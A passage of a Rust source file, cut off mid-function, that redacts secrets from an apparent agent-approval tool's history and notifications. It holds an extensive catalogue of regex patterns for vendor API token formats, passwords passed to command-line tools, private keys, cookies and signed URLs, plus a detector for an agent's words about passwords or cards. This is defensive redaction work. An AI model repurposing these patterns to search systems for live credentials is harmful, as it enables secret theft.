// Masks secrets in text that leaves the approval card: the history file and
// notifications. The card itself always shows the request exactly as it will
// run — a person approving a command must see all of it — but nothing that
// lingers on disk or in the notification centre should carry a live token.
//
// Every pattern names the parts it hides `secret`, `secret2`… and keeps the
// rest for context: `PASSWORD="•••"`, `curl -u admin:•••`. A word such as
// "token" or "password" in a sentence is not a secret: only a value written
// to it (`=`, `:`) or handed to a flag (`--password x`) is.

use std::ops::Range;
use std::sync::LazyLock;

use regex::{Captures, Regex};

/// What stands in the place of a secret.
pub const MASK: &str = "•••";

struct Pattern {
    re: Regex,
    /// Whether a match really holds a secret; None: it always does.
    check: Option<fn(&Captures) -> bool>,
}

fn p(pattern: &str) -> Pattern {
    // ASCII word boundaries: Unicode ones make long non-ASCII text slow to scan.
    let pattern = pattern.replace(r"\b", r"(?-u:\b)");
    Pattern { re: Regex::new(&pattern).expect("bad redaction pattern"), check: None }
}

fn checked(pattern: &str, check: fn(&Captures) -> bool) -> Pattern {
    Pattern { check: Some(check), ..p(pattern) }
}

/// Names that hold a secret: the long words may follow other letters in the
/// same word (`dbPassword`, `GITHUB_TOKEN`, `accessToken`) — of the `*_KEY`
/// names only those a key of that kind is (`SECRET_KEY_BASE`, `APP_KEY`,
/// `AccountKey`), not `PRIMARY_KEY` or `SORT_KEY`; the short ones
/// need one or more parts of their own before them (`DB_PASS`,
/// `MYSQL_ROOT_PASS`, `SMTP_AUTH_PWD`), so that `PWD` and `OLDPWD` — the
/// shell's folders — stay as they are.
const NAME: &str = r"(?:[a-z0-9_.-]*(?:password|passwd|passphrase|passcode|secret|token|api[_-]?key|access[_-]?key|secret[_-]?key(?:[_-]?base)?|client[_-]?secret|private[_-]?key|auth[_-]?key|account[_-]?key|(?:encryption|signing|master|app|jwt|hmac|session|license|openai|anthropic)[_-]?key|credentials?)|[a-z0-9]+(?:[_.-][a-z0-9]+)*[_.-](?:pass|pwd|pw))\d*";

/// A value: quoted (all of it, spaces and all) or bare.
const QUOTED: &str = r#""(?P<secret>[^"\n]*)"|'(?P<secret2>[^'\n]*)'"#;

/// What starts a name: the start, a separator, a quote or a bracket — or the
/// `=` or `:` in front of it in `--from-literal=password=…`,
/// `--env=DB_PASSWORD=…`, PowerShell's `$env:API_TOKEN = …` and npm's
/// `//registry/:_authToken=…`.
const BEFORE: &str = r#"(?:^|[\s?&;,{(\["'`=:])"#;

/// A password after a flag and a space: quoted, all of it, or bare — and then
/// not a flag of its own (`ldapsearch -w -x` is no password).
const VALUE: &str = r#"(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"-][^\s'"]*))"#;

/// Tokens that say by their first letters whose they are: how they start, what follows
/// and how much of it at least, and whether the start alone tells, for one that was cut
/// short (`cut_token`): `key-` and `pul-` are also how ordinary words begin.
///
/// A line each, so that a new vendor is a new line. All are random and have a digit or a
/// capital in them (`random`): `npm_config_registry` has the letters, not the sense.
const VENDORS: &[(&str, &str, bool)] = &[
    ("sk-(?:ant|proj)-", "[A-Za-z0-9_-]{16,}", true),
    ("gh[pousr]_", "[A-Za-z0-9]{20,}", true),
    ("github_pat_", "[A-Za-z0-9_]{20,}", true),
    // GitHub Apps and Actions since 2026: the app's number, then a JSON Web Token.
    (r"ghs_\d+_eyJ", "[A-Za-z0-9_.-]{20,}", true),
    ("gl(?:pat|dt|rt|cbt|ptt|ft|imt|oas|soat|agent|ffct)-", "[A-Za-z0-9_-]{16,}", true),
    (r"hv[sbr]\.", "[A-Za-z0-9_-]{20,}", true),
    ("(?:xox[abposr]|xapp)-", "[A-Za-z0-9-]{10,}", true),
    ("xoxe[.-]", "[A-Za-z0-9.-]{20,}", true),
    ("AIza", "[0-9A-Za-z_-]{30,}", true),
    (r"AQ\.", "[A-Za-z0-9_-]{30,}", true),
    (r"ya29\.", "[A-Za-z0-9_-]{20,}", true),
    ("GOCSPX-", "[A-Za-z0-9_-]{20,}", true),
    ("(?:sk|rk|pk)_(?:live|test)_", "[0-9A-Za-z]{16,}", true),
    ("whsec_", "[A-Za-z0-9+/=]{20,}", true),
    ("npm_", "[A-Za-z0-9]{30,}", true),
    ("hf_", "[A-Za-z0-9]{30,}", true),
    ("do[por]_v1_", "[a-f0-9]{40,}", true),
    (r"SG\.", r"[A-Za-z0-9_-]{16,}\.[A-Za-z0-9_-]{16,}", true),
    ("shp(?:at|ca|pa|ss)_", "[a-fA-F0-9]{32}", true),
    ("pypi-", "[A-Za-z0-9_-]{50,}", true),
    ("dckr_(?:pat|oat)_", "[A-Za-z0-9_-]{20,}", true),
    ("lin_(?:api|oauth)_", "[A-Za-z0-9]{30,}", true),
    ("PMAK-", "[A-Za-z0-9-]{20,}", true),
    ("sbp_", "[a-f0-9]{30,}", true),
    ("sb_secret_", "[A-Za-z0-9_-]{20,}", true),
    ("cf(?:ut|at|oat|k)_", "[A-Za-z0-9]{30,}", true),
    ("vc[piark]_", "[A-Za-z0-9]{24,}", true),
    ("ABSK", "[A-Za-z0-9+/=]{60,}", true),
    ("(?:ATATT3|ATCTT3|ATBB)", "[A-Za-z0-9_=-]{20,}", true),
    ("ntn_", "[A-Za-z0-9]{30,}", true),
    ("fig[dru]_", "[A-Za-z0-9_-]{20,}", true),
    ("gsk_", "[A-Za-z0-9]{30,}", true),
    ("xai-", "[A-Za-z0-9]{40,}", false),
    ("pplx-", "[A-Za-z0-9]{30,}", true),
    ("r8_", "[A-Za-z0-9]{30,}", false),
    ("glsa_", "[A-Za-z0-9_]{30,}", true),
    ("glc_", "[A-Za-z0-9+/=]{30,}", true),
    ("sntry[su]_", "[A-Za-z0-9+/=_-]{30,}", true),
    ("pscale_(?:tkn|pw|oauth)_", "[A-Za-z0-9_.=-]{20,}", true),
    ("nfp_", "[A-Za-z0-9]{30,}", true),
    ("fo1_", "[A-Za-z0-9_-]{30,}", true),
    ("fm[12][ar]?_", "[A-Za-z0-9+/=,_]{40,}", true),
    (r"dp\.(?:pt|st|ct|sa|scim|audit)\.", "[A-Za-z0-9._-]{30,}", true),
    ("bkua_", "[a-f0-9]{30,}", true),
    ("pul-", "[a-f0-9]{30,}", false),
    ("NRAK-", "[A-Z0-9]{20,}", true),
    ("rubygems_", "[a-f0-9]{40,}", true),
    ("tskey-(?:auth|api|client|webhook|scim)-", "[A-Za-z0-9-]{16,}", true),
    ("AGE-SECRET-KEY-1", "[A-Z0-9]{40,}", true),
    ("ops_eyJ", "[A-Za-z0-9+/=_-]{40,}", true),
    ("sq0(?:atp|csp)-", "[A-Za-z0-9_-]{20,}", true),
    ("dapi", "[a-f0-9]{32}", false),
    ("key-", "[a-f0-9]{32}", false),
    ("oy2", "[a-z0-9]{43}", false),
    ("re_", "[A-Za-z0-9]{6,}_[A-Za-z0-9]{16,}", false),
    ("tfp_", "[A-Za-z0-9_-]{40,}", false),
];

fn vendors() -> String {
    let each: Vec<String> = VENDORS.iter().map(|(start, rest, _)| format!("{start}{rest}")).collect();
    format!(r"\b(?P<secret>{})", each.join("|"))
}

/// A cookie handed to `curl -b` or `--cookie`: name=value pairs.
const COOKIE: &str =
    r#"(?:"(?P<secret>[^"\n]*=[^"\n]*)"|'(?P<secret2>[^'\n]*=[^'\n]*)'|(?P<secret3>[^\s'"]*=[^\s'"]*))"#;

/// A password glued to its flag: `7z a -pS3cret`, `/p:S3cret`.
const GLUED: &str = r#"(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#;

/// One of `tools` where a command starts — after a space, a separator or a
/// path's slash, not inside a longer word or after a dot (`archive.zip`) —
/// then the rest of that command up to `rest`.
fn after_tool(tools: &str, rest: &str) -> String {
    format!(r#"(?:^|[\s|;&(/'"\\])(?:{tools})(?:\.exe)?["']?\s(?:[^\n|;&]*?\s)?{rest}"#)
}

/// A value that looks like a credential rather than a word: it has a digit or
/// a symbol, or is long.
fn looks_secret(value: &str) -> bool {
    value.chars().count() >= 12 || value.chars().any(|c| c.is_ascii_digit() || !c.is_alphanumeric())
}

/// A digit or a capital: what a random token has, and most words haven't.
fn random(value: &str) -> bool {
    value.bytes().any(|b| b.is_ascii_digit() || b.is_ascii_uppercase())
}

/// A long word that nobody wrote: letters of both cases and digits thrown together, as no
/// name, no hash (one case) and no UUID has them. For the tokens nobody has listed.
fn thrown_together(word: &str) -> bool {
    let kind = |b: u8| match b {
        b'0'..=b'9' => 0,
        b'a'..=b'z' => 1,
        b'A'..=b'Z' => 2,
        _ => 3,
    };
    let kinds: Vec<u8> = word.bytes().map(kind).filter(|k| *k < 3).collect();
    let of = |k: u8| kinds.iter().filter(|x| **x == k).count();
    let pairs = |test: fn(u8, u8) -> bool| kinds.windows(2).filter(|w| test(w[0], w[1])).count();
    // In random letters and digits more than every second one is of another kind than the
    // one before it, and half the capitals stand before no small letter. In a name most
    // capitals begin a word: `rendersTheListOf12ItemsWhenTheStoreHas3Pages`.
    let (turns, words) = (pairs(|a, b| a != b), pairs(|a, b| a == 2 && b == 1));
    of(0) >= 3 && of(1) >= 3 && of(2) >= 3 && 5 * turns >= 2 * kinds.len() && 4 * words <= 3 * of(2)
}

fn value_of<'t>(c: &Captures<'t>) -> &'t str {
    ["secret", "secret2", "secret3"].iter().find_map(|n| c.name(n)).map_or("", |m| m.as_str())
}

/// A base64 credential (`"auth": "dXNlcjpwYXNz"`), not a word (`"auth": "required"`).
fn looks_base64(value: &str) -> bool {
    value.len() >= 8 && value.bytes().any(|b| b.is_ascii_digit() || b.is_ascii_uppercase() || b"+/=".contains(&b))
}

/// A port to publish (`27017:27017`, `127.0.0.1:8080:80/tcp`, `8080`): what
/// `docker run --name mongo -p` takes, not a password.
fn a_port(value: &str) -> bool {
    let v = value.trim_end_matches("/tcp").trim_end_matches("/udp");
    v.bytes().all(|b| b.is_ascii_digit() || b == b':' || b == b'.') && (v.contains(':') || (1..=5).contains(&v.len()))
}

/// A path handed to `--private-key` or `--token-file` is not the secret.
fn not_a_path(c: &Captures) -> bool {
    let v = value_of(c);
    !(v.starts_with('/') || v.starts_with("./") || v.starts_with("../") || v.starts_with("~/") || v.starts_with('@'))
}

/// A plain word of prose rather than a credential: letters only, lower case
/// after the first, and not too long — "automatically", "documentation".
fn a_plain_word(value: &str) -> bool {
    let mut chars = value.chars();
    chars.next().is_some_and(char::is_alphabetic)
        && chars.all(|c| c.is_alphabetic() && !c.is_uppercase())
        && value.chars().count() <= 20
}

/// Keys that are known by their own looks, whatever stands beside them.
static KEYS: LazyLock<Vec<Pattern>> = LazyLock::new(keys);

fn keys() -> Vec<Pattern> {
    vec![
        // PEM and PGP private keys, whole block; a PuTTY key file's private
        // lines (its header, public lines and comment stay) — base64 lines
        // only, so the words "Private-Lines: 1" can't hide what follows.
        p(
            r"(?s)(?P<secret>-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----.*?(?:-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----|$))",
        ),
        p(
            r"\bPrivate-Lines:[ \t]*\d+(?:\r?\n|\\r?\\n)(?P<secret>[A-Za-z0-9+/=]+(?:(?:\r?\n|\\r?\\n)[A-Za-z0-9+/=]+)*?)(?:(?:\r?\n|\\r?\\n)Private-(?:MAC|Hash):|(?:\r?\n|\\r?\\n)?$)",
        ),
        // Vendor tokens with a recognisable prefix.
        checked(&vendors(), |c| random(value_of(c))),
        // Other `sk-` keys: `risk-sk-dashboard-production` is a name.
        checked(r"\b(?P<secret>sk-[A-Za-z0-9_-]{16,})", |c| random(&value_of(c)[3..])),
        p(r"\b(?P<secret>(?:AKIA|ASIA)[0-9A-Z]{16})\b"),
        // Named in the middle or at the end: HashiCorp's, Airtable's, a Telegram bot's own.
        p(r"\b(?P<secret>[A-Za-z0-9]{14}\.atlasv1\.[A-Za-z0-9_=-]{40,})"),
        p(r"\b(?P<secret>pat[A-Za-z0-9]{14}\.[a-f0-9]{64})"),
        p(r"\b(?P<secret>\d{8,10}:AA[A-Za-z0-9_-]{33})"),
    ]
}

static PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| {
    let named = vec![
        // JSON Web Tokens.
        p(r"(?:^|[^A-Za-z0-9])(?P<secret>eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,})"),
        // Webhook addresses that are the credential themselves.
        p(r"(?i)\bhooks\.slack\.com/(?:services|workflows|triggers)/(?P<secret>[A-Za-z0-9/_-]+)"),
        p(r"(?i)\bdiscord(?:app)?\.com/api/webhooks/\d+/(?P<secret>[A-Za-z0-9_-]+)"),
        p(r"(?i)\bapi\.telegram\.org/(?:file/)?bot(?P<secret>\d+:[A-Za-z0-9_-]+)"),
        p(r"(?i)\.webhook\.office\.com/webhookb2/(?P<secret>[^\s'\x22]+)"),
        // Authorization headers: keep the scheme, hide the credential — and
        // never take the scheme's own name for the credential.
        p(
            r#"(?i)\b(?:authorization|proxy-authorization)\s*[:=]\s*["']?(?:bearer|basic|token|bot|digest)\s+(?P<secret>[^\s"',;]{6,})"#,
        ),
        checked(r#"(?i)\b(?:authorization|proxy-authorization)\s*[:=]\s*["']?(?P<secret>[^\s"',;]{6,})"#, |c| {
            !matches!(value_of(c).to_ascii_lowercase().as_str(), "bearer" | "basic" | "token" | "bot" | "digest")
        }),
        p(r#"(?i)(?:[:=]\s*["']?|-)bearer\s+(?P<secret>[A-Za-z0-9._~+/=-]{12,})"#),
        checked(r"(?i)\bbearer\s+(?P<secret>[A-Za-z0-9._~+/=-]{12,})", |c| !a_plain_word(value_of(c))),
        // Cookies are sessions: their name=value pairs, not the URL or the
        // command after the header, and not a sentence that says "cookie:".
        p(r#"(?i)\b(?:set-)?cookie\s*:\s*(?P<secret>[^\s=;"']+=[^\s;"']*(?:;\s*[^\s=;"']+=[^\s;"']*)*;?)"#),
        p(&format!(r"(?i)(?:^|\s)--cookie\s+{COOKIE}")),
        p(&after_tool("curl", &format!(r"-b\s+{COOKIE}"))),
        // Basic auth on a command line: `curl -u user:password`, `--user`, for
        // the HTTP and FTP clients whose `-u` takes a password (`docker run -u
        // 1000:1000` and `rsync -u host:path` are no secret); smbclient's
        // `-U user%password`.
        p(
            r#"(?i)(?:^|[\s|;&(/'"])(?:curl|wget|http|https|xh|lftp|ftp|aria2c)(?:\.exe)?\s(?:[^\n|;&]*?\s)?(?:-u|--user|--proxy-user|--http-user|--ftp-user)\s*=?\s*(?:'[^':\n]*:(?P<secret>[^'\n]+)'|"[^":\n]*:(?P<secret2>[^"\n]+)"|[^\s:'"]+:(?P<secret3>[^\s'"]+))"#,
        ),
        p(r#"\bsmbclient\b[^\n|;&]*?\s-U\s+[^\s%]+%(?P<secret>[^\s'"]+)"#),
        // Passwords handed to a short flag.
        p(
            r#"\b(?:mysql|mysqldump|mysqladmin|mysqlimport|mysqlshow|mysqlcheck|mysqlsh|mariadb|mariadb-dump)\b[^\n|;&]*?\s-p(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#,
        ),
        p(r#"\bsshpass\b[^\n|;&]*?\s-p\s*(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#),
        p(
            r#"\bredis-cli\b[^\n|;&]*?\s(?:-a|--pass)\s+(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#,
        ),
        p(
            r#"\b(?:docker|podman|buildah|skopeo|helm|oras|nerdctl|crane|regctl|az)\b[^\n|;&]*?\blogin\b[^\n|;&]*?\s-p\s+(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#,
        ),
        p(r#"\s-pass(?:in|out)?\s+pass:(?P<secret>[^\s'"]+)"#),
        p(r#"\bopenssl\b[^\n|;&]*?\s-k\s+(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#),
        // More tools that take a password after a short flag of their own:
        // keytool's and jarsigner's store and key passwords (a `:env` or
        // `:file` one names where it is) and keytool's new one, sqlcmd and bcp
        // -P, the LDAP tools' -w, zip -P, 7-Zip's -p, twine, rdesktop and the
        // MongoDB tools' -p (not a port `docker run --name mongo -p` publishes),
        // FreeRDP's /p:.
        p(&format!(r"(?:^|\s)-(?:src|dest)?(?:storepass|keypass)\s+{VALUE}")),
        p(&after_tool("keytool", &format!(r"-new\s+{VALUE}"))),
        p(&after_tool("sqlcmd|bcp", &format!(r"-P\s*{VALUE}"))),
        p(&after_tool(
            "ldap(?:search|modify|add|delete|passwd|whoami|compare|modrdn|exop|url)",
            &format!(r"-w\s+{VALUE}"),
        )),
        p(&after_tool("zip|unzip", &format!(r"-P\s+{VALUE}"))),
        p(&after_tool("7z[az]?", &format!(r"-p{GLUED}"))),
        p(&after_tool("twine|rdesktop", &format!(r"-p\s+{VALUE}"))),
        checked(
            &after_tool(
                "mongosh|mongo|mongodump|mongorestore|mongoexport|mongoimport|mongostat|mongotop|mongofiles",
                &format!(r"-p\s+{VALUE}"),
            ),
            |c| !a_port(value_of(c)),
        ),
        p(&after_tool("(?:x|wl|sdl-)?freerdp3?", &format!(r"/p:{GLUED}"))),
        // htpasswd -b takes the password last: after the user with -n, after
        // the file and the user without (`-C 12` is a cost, not a name).
        checked(&format!(r"\bhtpasswd\s+(?P<flags>(?:-[A-Za-z]+\s+(?:\d+\s+)?)+)[^\s-]\S*\s+{VALUE}"), |c| {
            c.name("flags").is_some_and(|f| f.as_str().contains('b') && f.as_str().contains('n'))
        }),
        checked(
            &format!(r"\bhtpasswd\s+(?P<flags>(?:-[A-Za-z]+\s+(?:\d+\s+)?)+)[^\s-]\S*\s+[^\s-]\S*\s+{VALUE}"),
            |c| c.name("flags").is_some_and(|f| f.as_str().contains('b') && !f.as_str().contains('n')),
        ),
        // `net use \\host\share PASSWORD /user:…`, or the password after the user.
        checked(
            r#"(?i)\bnet\s+use\b(?:\s+(?:[a-z]:|\*))?\s+\\\\\S+\s+(?:"(?P<secret>[^"\n]*)"|(?P<secret3>[^\s/"][^\s"]*))"#,
            |c| value_of(c) != "*",
        ),
        checked(
            r#"(?i)\bnet\s+use\b[^\n|;&]*?\s/user:\S+\s+(?:"(?P<secret>[^"\n]*)"|(?P<secret3>[^\s/"][^\s"]*))"#,
            |c| value_of(c) != "*",
        ),
        // A .netrc entry: machine, login, password — never a bare "password x".
        p(
            r#"\b(?:machine(?:\s|\\n)+\S+|default)(?:\s|\\n)+login(?:\s|\\n)+\S+(?:\s|\\n)+password(?:\s|\\n)+(?P<secret>[^\s'"\\]+)"#,
        ),
        // SQL: `CREATE USER … PASSWORD '…'`, MySQL's `IDENTIFIED BY '…'`.
        // Single quotes only: double ones quote a name.
        p(r#"(?i)\b(?:(?:ENCRYPTED\s+)?PASSWORD|IDENTIFIED(?:\s+WITH\s+\S+)?\s+BY)\s+'(?P<secret>[^'\n]*)'"#),
        // PowerShell: a plain-text secure string, a variable set for good.
        p(
            r#"(?i)\bConvertTo-SecureString(?:\s+-(?:AsPlainText|Force)(?::\$true)?)*\s+(?:-String\s+)?(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)")"#,
        ),
        p(&format!(r#"(?i)SetEnvironmentVariable\(\s*['"]{NAME}['"]\s*,\s*(?:{QUOTED})"#)),
        // `gh secret set NAME --body …`.
        p(
            r#"\bgh\s+secret\s+set\b[^\n|;&]*?\s(?:--body|-b)(?:\s+|=)(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s'"]+))"#,
        ),
        // A password piped into a login, sudo or chpasswd: `echo '…' | docker
        // login --password-stdin`, `echo … | sudo -S …`, `echo 'root:…' |
        // chpasswd`. printf's format before it is not the password; sudo's
        // -S, not pacman's (`echo y | sudo pacman -S vim`).
        p(
            r#"\b(?:echo(?:\s+-[neE]+)*|printf(?:\s+(?:'[^'\n]*%[^'\n]*'|"[^"\n]*%[^"\n]*"|[^\s'"|]*%[^\s'"|]*))?)\s+(?:'(?P<secret>[^'\n]*)'|"(?P<secret2>[^"\n]*)"|(?P<secret3>[^\s|'"]+))\s*\|[^\n;&]*?(?:--password-stdin\b|--with-token\b|\bchpasswd\b|\bpasswd\s+--stdin\b|\bsudo(?:\s+-[A-Za-z]*[ugpCDhrtTU]\s+[^\s-]\S*|\s+-[A-Za-z]+)*\s+-[A-Za-z]*S\b)"#,
        ),
        // A signed URL's signature (Azure SAS, AWS, Google); a connection
        // string's password after its user (ODBC).
        p(r#"(?i)[?&](?:sig|signature|x-amz-signature|x-goog-signature)=(?P<secret>[^&\s"'#]+)"#),
        p(r#"(?i)\b(?:uid|user\s*id)\s*=[^;'"\n]*;\s*pwd\s*=\s*(?P<secret>[^;'"\s)]+)"#),
        // npm's `_auth=` (base64 user:password) and a registry login in a
        // Docker config.
        p(r#"(?:^|[\s:/])_auth\s*=\s*(?P<secret>[^\s'"]+)"#),
        checked(r#""auth"\s*:\s*"(?P<secret>[A-Za-z0-9+/=]{8,})""#, |c| looks_base64(value_of(c))),
        // NAME="a quoted value", whole: `PASSWORD="correct horse battery staple"`.
        p(&format!(r#"(?i){BEFORE}-{{0,2}}["']?{NAME}["']?\s*[:=]\s*(?:{QUOTED})"#)),
        // NAME=value, bare: `DB_PASS=hunter2`, `?token=…&`.
        p(&format!(r#"(?i){BEFORE}-{{0,2}}["']?{NAME}["']?\s*=\s*(?P<secret3>[^\s"'&;,)}}]+)"#)),
        // NAME: value — a header or YAML. A plain word there must look like a
        // credential: "Password: change it" is a sentence.
        checked(&format!(r#"(?i){BEFORE}["']?(?P<name>{NAME})["']?\s*:\s*(?P<secret3>[^\s"',;)}}]+)"#), |c| {
            let name = c.name("name").map_or("", |m| m.as_str());
            name.contains(['_', '-', '.']) || looks_secret(value_of(c))
        }),
        // --flag value: `--password hunter2`, `--api-key abc`.
        checked(&format!(r#"(?i)(?:^|\s)--?{NAME}\s+(?:{QUOTED}|(?P<secret3>[^\s"'<>|-][^\s"']*))"#), not_a_path),
        // identifier value: `aws configure set aws_secret_access_key wJalr…`.
        // A plain word after it is prose: "pass GITHUB_TOKEN automatically";
        // a redirection is none either: `gh secret set API_TOKEN < token.txt`.
        checked(
            &format!(
                r#"(?i)(?:^|\s)(?:[a-z0-9]+[_.-][a-z0-9_.-]*{NAME})\s+(?:{QUOTED}|(?P<secret3>[^\s"'<>|-][^\s"']*))"#
            ),
            |c| looks_secret(value_of(c)) && not_a_path(c) && !a_plain_word(value_of(c)),
        ),
        // Credentials in URLs: scheme://user:password@host, and Redis's
        // scheme://:password@host with no user.
        p(r"(?i)\b[a-z][a-z0-9+.-]*://[^\s/:@]*:(?P<secret>[^\s/@]{3,})@"),
        // What is left: a long word nobody wrote.
        checked(r"(?:^|[^A-Za-z0-9_.-])(?P<secret>[A-Za-z0-9_-]{32,})", |c| thrown_together(value_of(c))),
    ];
    keys().into_iter().chain(named).collect()
});

/// Code that reads a value from somewhere else: `password = os.environ[…]`,
/// `-Credential (Get-Credential)`. Compared without case.
const READS: [&str; 14] = [
    "os.environ[",
    "os.environ.get(",
    "os.getenv(",
    "getenv(",
    "process.env.",
    "process.env[",
    "ENV[",
    "ENV.fetch(",
    "System.getenv(",
    "Environment.GetEnvironmentVariable(",
    "std::env::var(",
    "env::var(",
    "(Get-Credential",
    "(Read-Host",
];

/// A value that hides nothing: empty, masked already, or naming another —
/// `$DB_PASS`, `${TOKEN}`, `$(cat secret)`, `$env:TOKEN`, `$1`, `%TOKEN%`,
/// `<token>`, `os.environ[…]` — or only brackets and shell operators (the `{`
/// of a JSON object, the `}}` of `${{ secrets.X }}`, `&&`). A dollar names a
/// variable only as the whole value, or before a path or another variable
/// (`$HOME/key.json`, `$A$B`): `$uperS3cret!2024` or `$PREFIX-abc123def456`
/// is a secret that starts with one. And never inside single quotes
/// (`single_quoted`), where a shell takes the dollar as itself.
fn is_reference(value: &str, single_quoted: bool) -> bool {
    static EXPANSION: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"^(?:\$\{.*|\$\(.*|\$(?:(?i:env):)?[A-Za-z_]\w*(?:[/\\$].*)?|\$\d+|\$[@*#?$!-])$")
            .expect("bad pattern")
    });
    let v = value.trim();
    v.is_empty()
        || v == MASK
        || !single_quoted && EXPANSION.is_match(v)
        || v.starts_with('%') && v.ends_with('%') && v.len() > 2
        || v.starts_with('<') && v.ends_with('>')
        || READS.iter().any(|r| v.get(..r.len()).is_some_and(|head| head.eq_ignore_ascii_case(r)))
        || v.bytes().all(|b| b"{}[]()<>|&;".contains(&b))
}

/// Whether `m`, a part of the match `whole`, sits inside single quotes: a
/// quote right after it, and an odd number of them between the start of the
/// match and it (`'$x'`, `'DB_PASSWORD=$x'`, `'admin:$x'`).
fn single_quoted(hay: &str, whole: &regex::Match, m: &regex::Match) -> bool {
    hay[m.end()..].starts_with('\'') && hay[whole.start()..m.start()].matches('\'').count() % 2 == 1
}

/// A vendor token cut short at the end of a text: its prefix and the rest of
/// what is there. Whole, such tokens are masked by `PATTERNS`; cut, they are
/// too short for those to recognise. The prefix starts a word of its own
/// (not `my-sk-project`).
static CUT_TOKEN: LazyLock<Regex> = LazyLock::new(|| {
    let starts = VENDORS.iter().filter(|(_, _, tells)| *tells).map(|(start, ..)| *start);
    let starts: Vec<&str> = ["AKIA", "ASIA", "sk-", "eyJ"].into_iter().chain(starts).collect();
    Regex::new(&format!(
        r"(?:^|[^A-Za-z0-9_.-])(?P<token>(?P<prefix>{})(?P<rest>[A-Za-z0-9._+/=-]*))$",
        starts.join("|")
    ))
    .expect("bad cut-token pattern")
});

/// Where a vendor token cut short starts at the end of `text`, if one does.
/// It needs a few characters after its prefix — fewer tell nothing, and
/// `sk-dir`, `SG.txt` or `hf_model` are ordinary words — with a digit or a
/// capital among them, as random tokens have: `sk-learn-examples` is a name.
fn cut_token(text: &str) -> Option<usize> {
    let c = CUT_TOKEN.captures(text)?;
    let rest = c.name("rest").map_or("", |m| m.as_str());
    let least = if &c["prefix"] == "eyJ" { 6 } else { 8 };
    (rest.len() >= least && random(rest)).then(|| c.name("token").map_or(0, |m| m.start()))
}

/// A URL that ends in a port, `http://localhost:8080`, not a password cut
/// before its `@`.
fn ends_in_a_port(text: &str) -> bool {
    text.rsplit_once(':')
        .is_some_and(|(_, port)| (1..=5).contains(&port.len()) && port.bytes().all(|b| b.is_ascii_digit()))
}

/// `redact`, for a text that was cut short — a notification body built from
/// the first characters of a command or question. Whatever secret the cut
/// left unfinished at the end is masked as well, so not even its first part
/// shows: a vendor token (`ghp_ABCDEFGH…`), a quoted value whose quote never
/// closes (`DB_PASSWORD="correct hor`), a URL's password before its `@`
/// (`https://admin:SuperSecr`), or a value after a secret's name that is too
/// short yet to look like one (`password: hunt`).
pub fn redact_cut(text: &str) -> String {
    let out = redact(text);
    if out.ends_with(MASK) {
        return out;
    }
    if let Some(at) = cut_token(&out) {
        return format!("{}{MASK}", &out[..at]);
    }
    // Go on the way the secret would have: a closing quote, the `@` before a
    // URL's host, or a digit (a value with a digit looks like a credential).
    // If the text so finished hides something that runs into that ending,
    // the end of the text was part of a secret.
    let nothing_of_the_text = format!("{out}{MASK}");
    for ending in ["\"", "'", "@x", "0"] {
        if ending == "@x" && ends_in_a_port(text) {
            continue;
        }
        let finished = redact(&format!("{text}{ending}"));
        let masked = if ending == "0" {
            // The digit went into the mask, if anything was masked.
            finished.ends_with(MASK).then_some(finished.as_str())
        } else {
            finished.strip_suffix(ending).filter(|head| head.ends_with(MASK))
        };
        // A mask over the added ending alone (`password: ` cut before its
        // value) hides nothing that was there.
        if let Some(masked) = masked.filter(|masked| *masked != nothing_of_the_text) {
            return masked.to_string();
        }
    }
    out
}

// ── What an agent types ───────────────────────────────────────────────────────

/// Whether an agent's own words about what it does name a password, a code or a card.
/// They are nearly always English (risk/screen.rs).
pub fn names_secret(words: &str) -> bool {
    static NAMES: LazyLock<Regex> = LazyLock::new(|| {
        p(r"(?i)\bpass ?(?:words?|codes?|phrases?)\b|(?-i:\bPIN\b)|\bpin (?:code|number)|\bcv[vc]2?\b|\botp\b|\b(?:credit|debit|bank|payment) cards?\b|\bcard(?:['\u{2019}]s)? (?:number|expiry|security)|\b(?:enter|type|typing|fill|paste|pasting)\w*\b[^.]{0,30}\bcard (?:details?|data|info\w*)|\b(?:verification|security|one-time|login|sign-in|2fa|two-factor|backup|recovery|confirmation|authentication|access|sms|\w+-digit) codes?\b|\b(?:seed|recovery) phrase|\b(?:private|secret|api|access) keys?\b|\b(?:access|api|auth\w*) tokens?\b|\bsocial security\b")
            .re
    });
    NAMES.is_match(words)
}

/// Whether a text is, or holds, something that is masked outside the card.
pub fn is_secret(text: &str) -> bool {
    redact(text) != text
}

/// Whether a line of a file has a key written out in it: one known by its own looks, or a value nobody would think of
/// beside a name that says what it is. What is masked elsewhere to be on the safe side (`password: hunter2` in a test)
/// is no reason to hold a file back; nor is an example, or the name of a variable.
pub fn holds_a_key(line: &str) -> bool {
    static NAMED: LazyLock<Pattern> = LazyLock::new(|| {
        checked(&format!(r#"(?i){BEFORE}["']?{NAME}["']?\s*[:=]\s*["'](?P<secret>[^"'\s]{{12,}})["']"#), |c| {
            const STANDS_FOR_ONE: [&str; 9] =
                ["your", "change", "example", "test", "dummy", "fake", "placeholder", "xxx", "***"];
            let value = value_of(c).to_ascii_lowercase();
            let mixed = value.bytes().any(|b| b.is_ascii_digit()) && value.bytes().any(|b| b.is_ascii_alphabetic());
            mixed && !is_reference(&value, false) && !STANDS_FOR_ONE.iter().any(|start| value.starts_with(start))
        })
    });
